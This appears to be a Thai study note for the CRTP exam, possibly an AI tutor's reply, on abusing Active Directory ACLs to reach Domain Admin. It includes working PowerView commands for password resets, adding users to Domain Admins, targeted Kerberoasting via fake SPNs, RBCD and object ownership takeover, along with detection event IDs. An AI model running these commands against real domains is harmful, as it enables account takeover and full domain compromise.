## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Privilege Escalation / Lateral Movement / Persistence** — ACL Abuse ไม่ได้อยู่แค่ขั้นเดียว แต่ใช้ได้หลายช่วงมากที่สุดในบรรดาเทคนิคที่เรียนมาทั้งหมด เพราะมันคือ **"การใช้สิทธิ์ที่มีอยู่แล้วในทางที่ผิด"** ไม่ใช่การเจาะช่องโหว่เทคนิค
- เปรียบเทียบ: ACL (Access Control List) คือ **"รายชื่อคนที่มีกุญแจ และกุญแจแต่ละดอกเปิดได้แค่ไหน"** ที่ติดไว้บน object ทุกชิ้นใน AD (user, group, computer, GPO) — ACL Abuse คือการที่คุณ**มีกุญแจดอกหนึ่ง แล้วใช้มันทำสิ่งที่คนออกแบบระบบไม่ได้ตั้งใจให้ทำ** เช่น กุญแจที่ "แก้ข้อมูล" ถูกเอาไปใช้ "ตั้งรหัสผ่านใหม่" แทน

> 💡 **ACL ใน AD มีสองชั้น:**
> 
> - **DACL (Discretionary ACL)** — รายชื่อว่าใครทำอะไรกับ object นี้ได้บ้าง (อันนี้คือที่เราสนใจ)
> - **SACL (System ACL)** — รายชื่อว่าจะ log การกระทำอะไรบ้าง (ของ Blue Team)

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] สิทธิ์ที่ต้องมี: มี **ACE (Access Control Entry)** อย่างน้อย 1 อย่างที่เป็นประโยชน์บน object เป้าหมาย
- [ ] เครื่องมือที่ต้องมี: PowerView, SharpHound + BloodHound (หา ACL ที่ exploit ได้)
- [ ] ข้อมูลที่ต้องรู้ก่อน: รู้ว่าตัวเองมีสิทธิ์อะไรบน object ไหนบ้าง

> 💡 **ACE คืออะไร:** แต่ละบรรทัดใน ACL เรียกว่า ACE — เช่น "user A มีสิทธิ์ GenericWrite บน object B" คือ 1 ACE ครับ

---

## ⚔️ ACE ที่ exploit ได้บ่อยที่สุด (แยกตามประเภท)

ผมจะแบ่งเป็น 5 ประเภทตามความอันตราย เรียงจากอันตรายสุดไปน้อยสุดครับ

---

### 1️⃣ GenericAll — สิทธิ์เทพสุด "ทำได้ทุกอย่าง"

**เปรียบเทียบ:** เหมือนมี **"กุญแจ master ของห้องนั้น"** ทำได้ทุกอย่างกับ object นั้นเลย

**ถ้ามี GenericAll บน User:**

```powershell
# ตั้งรหัสผ่านใหม่ให้ user นั้นได้เลย โดยไม่ต้องรู้รหัสเดิม
Set-DomainUserPassword -Identity TargetUser -AccountPassword (ConvertTo-SecureString "NewPass123!" -AsPlainText -Force)
```

**ถ้ามี GenericAll บน Group:**

```powershell
# เพิ่มตัวเองเข้า group นั้นได้เลย
Add-DomainGroupMember -Identity 'Domain Admins' -Members 'hacker'
```

**ถ้ามี GenericAll บน Computer:**

```powershell
# ทำ RBCD ได้ทันที (จำได้ไหมครับ? GenericAll = WriteProperty ด้วย)
Set-DomainObject -Identity TargetPC -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}
```

---

### 2️⃣ GenericWrite — "แก้ attribute ได้ทุกอย่าง"

**เปรียบเทียบ:** เหมือนมีสิทธิ์ **"แก้ข้อมูลในแฟ้มประวัติ"** ของ object นั้น — เปลี่ยน attribute ได้ แต่ลบทิ้งไม่ได้

**ถ้ามี GenericWrite บน User:**

```powershell
# เพิ่ม SPN ให้ user นั้น แล้วทำ Kerberoasting ต่อ!
Set-DomainObject -Identity TargetUser -Set @{serviceprincipalname='fake/NOTHING'}

# จากนั้น Kerberoast เพื่อดึง hash ออกมา crack
Get-DomainSPNTicket -SPN "fake/NOTHING" | fl
```

> เปรียบเทียบ: เราแอบ **"ติดป้าย Service"** ให้ user คนนั้น แล้ว Kerberos จะออกตั๋วที่เข้ารหัสด้วยรหัสผ่านของ user คนนั้นมาให้เรา → เอาไป crack offline ได้

**ถ้ามี GenericWrite บน Group:**

```powershell
# เพิ่มตัวเองเข้า group ได้เหมือน GenericAll
Add-DomainGroupMember -Identity 'TargetGroup' -Members 'hacker'
```

**ถ้ามี GenericWrite บน Computer:**

```powershell
# ทำ RBCD ได้เช่นกัน (เหมือน GenericAll บน computer)
```

---

### 3️⃣ WriteDACL — "แก้รายชื่อกุญแจของ object นั้น"

**เปรียบเทียบ:** เหมือนมีสิทธิ์ **"เขียนชื่อตัวเองลงในรายชื่อคนที่มีกุญแจ"** — ตอนแรกอาจไม่มีสิทธิ์อะไร แต่ WriteDACL ทำให้คุณ**เพิ่มสิทธิ์อื่นให้ตัวเองได้ก่อน** แล้วค่อยใช้สิทธิ์ใหม่นั้นอีกที

```powershell
# เพิ่ม GenericAll ให้ตัวเองบน object เป้าหมาย
Add-DomainObjectAcl -TargetIdentity 'Domain Admins' -PrincipalIdentity 'hacker' -Rights All

# ตอนนี้มี GenericAll แล้ว → ทำตามขั้นตอนของ GenericAll ข้างบนได้เลย
Add-DomainGroupMember -Identity 'Domain Admins' -Members 'hacker'
```

> WriteDACL เหมือน **"กุญแจที่ใช้ทำกุญแจดอกอื่น"** ไม่ได้เปิดประตูโดยตรง แต่ทำให้คุณผลิตกุญแจที่เปิดได้ทีหลัง

---

### 4️⃣ WriteOwner — "เปลี่ยนเจ้าของ object"

**เปรียบเทียบ:** เหมือนมีสิทธิ์ **"เปลี่ยนชื่อในโฉนดที่ดิน"** — ถ้าคุณเป็นเจ้าของ object คุณก็แก้ ACL ของมันได้ตามใจชอบ

```powershell
# ขั้นที่ 1: เปลี่ยนเจ้าของ object เป้าหมายมาเป็นตัวเอง
Set-DomainObjectOwner -Identity 'Domain Admins' -OwnerIdentity 'hacker'

# ขั้นที่ 2: พอเป็นเจ้าของแล้ว เพิ่ม WriteDACL ให้ตัวเองได้เลย
Add-DomainObjectAcl -TargetIdentity 'Domain Admins' -PrincipalIdentity 'hacker' -Rights WriteDACL

# ขั้นที่ 3: มี WriteDACL แล้ว → เพิ่ม GenericAll → ทำต่อได้เลย
```

> เห็นไหมครับว่า **WriteOwner → WriteDACL → GenericAll** เป็นการ **"ปีนบันได"** ทีละขั้น จาก สิทธิ์เล็กน้อย → สิทธิ์สูงสุด

---

### 5️⃣ ForceChangePassword — "บังคับเปลี่ยนรหัสผ่าน user"

**เปรียบเทียบ:** เหมือน **"แผนก IT ที่มีสิทธิ์ reset รหัสผ่านให้พนักงาน"** — ไม่ต้องรู้รหัสเดิมเลย

```powershell
# เปลี่ยนรหัสผ่าน user เป้าหมายได้ทันที
Set-DomainUserPassword -Identity TargetUser -AccountPassword (ConvertTo-SecureString "Hacked123!" -AsPlainText -Force) -Verbose
```

> ⚠️ **ข้อเสียของท่านี้:** user จะ**รู้ตัวทันที**ว่ารหัสผ่านถูกเปลี่ยน เพราะ login ด้วยรหัสเดิมไม่ได้แล้ว — ท่านี้จึงเหมาะแค่ตอนที่ไม่ห่วงเรื่อง noise ครับ

---

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- แต่ละ ACE ให้ผลลัพธ์ต่างกัน แต่จุดหมายปลายทางเหมือนกันคือ **ยกระดับสิทธิ์ขึ้นไปเรื่อยๆ จนถึง Domain Admin**
- BloodHound ช่วยหา "เส้นทาง" ที่ต่อ ACE เข้าหากันเพื่อไปถึง Domain Admin ได้แบบ visualize เลย

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- มี GenericWrite บน User → ทำ **[[Kerberoasting]]** (Set SPN แล้ว crack hash)
- มี GenericAll/WriteDACL บน Group → เพิ่มตัวเองเข้า **Domain Admins**
- มี GenericAll/GenericWrite บน Computer → ทำ **[[Resource-Based Constrained Delegation (RBCD)]]** ต่อ
- เข้าถึง Domain Admin แล้ว → **[[DCSync]]** → **[[Golden Ticket]]**

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- **Event ID 5136** — Directory Service object ถูกแก้ไข (จับได้เมื่อมีการแก้ ACL)
- **Event ID 4728/4732** — มีการเพิ่ม member เข้า security group
- การเปลี่ยนแปลง ACL บน **high-value objects** (Domain Admins, AdminSDHolder) เป็นสัญญาณแดงที่ควร alert ทันที

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **คำถามฮิตที่สุด:** "หาว่า user ไหนมี ACE อันตรายบ้าง ทำยังไง?" → ตอบได้เลยว่าใช้:

```powershell
# หา ACL ที่น่าสงสัยบน Domain Admins group
Get-DomainObjectAcl -Identity 'Domain Admins' -ResolveGUIDs | Where-Object {$_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteOwner|WriteDACL|ForceChangePassword"}
```

- **BloodHound คือเครื่องมือที่ CRTP แนะนำให้ใช้หา ACL path** — มันจะวาด graph ให้เห็นว่า จาก user ธรรมดาตัวเอง ต้องกระโดดผ่าน ACE อะไรบ้างถึงจะไปถึง Domain Admin ได้
    
- **สรุปสิทธิ์ทั้งหมดแบบเปรียบเทียบ:**
    

|ACE|เปรียบเหมือน|ใช้ทำอะไร|
|---|---|---|
|GenericAll|กุญแจ master|ทำได้ทุกอย่างกับ object นั้น|
|GenericWrite|แก้แฟ้มประวัติ|แก้ attribute ทุกอย่าง (เช่น ใส่ SPN)|
|WriteDACL|ทำกุญแจดอกใหม่|เพิ่มสิทธิ์ให้ตัวเองก่อน แล้วค่อยใช้|
|WriteOwner|เปลี่ยนโฉนด|เอา object มาเป็นของตัวเอง แล้วแก้ ACL ต่อ|
|ForceChangePassword|IT reset รหัส|เปลี่ยนรหัสผ่าน user ได้ทันที (แต่ noisy)|

---

**ภาพรวม "บันไดสิทธิ์" ACL Abuse:**

```
ForceChangePassword          WriteOwner
(เข้า account เป้าหมายได้)      │
        │                        ▼
        │                    WriteDACL
        │                        │
        ▼                        ▼
GenericWrite ──────────> GenericAll
(ใส่ SPN → Kerberoast)   (ทำได้ทุกอย่าง)
                                 │
                    ┌────────────┼────────────┐
                    ▼            ▼            ▼
             เพิ่มตัวเอง      ทำ RBCD     ตั้งรหัส
             เข้า DA group   บน computer  ผ่านใหม่
                    │
                    ▼
               Domain Admin
                    │
                    ▼
               DCSync → Golden Ticket
```

อยากเรียนต่อเรื่องไหนครับ? แนะนำ **Kerberoasting** (ที่พูดถึงตอน GenericWrite) หรือ **BloodHound** วิธีใช้งานจริงในการหา attack path ครับ